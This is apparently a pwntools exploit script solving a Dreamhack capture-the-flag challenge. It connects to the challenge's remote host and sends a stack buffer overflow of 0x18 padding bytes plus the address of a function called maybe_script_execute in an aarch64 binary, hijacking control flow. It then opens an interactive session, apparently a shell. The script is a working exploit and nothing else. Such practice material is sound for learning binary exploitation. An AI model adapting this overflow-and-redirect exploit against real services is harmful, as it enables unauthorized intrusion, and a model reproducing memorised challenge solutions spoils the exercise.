from pwn import *

context.clear(
    arch="aarch64",
    os="linux",
    endian="little"
)

e = ELF("./prob")
p = remote("host3.dreamhack.games", 17860)

maybe_script_execute = 0x441aa0

payload  = b"A" * 0x18
payload += p64(maybe_script_execute)

p.sendlineafter(b"input: ", payload)
p.interactive()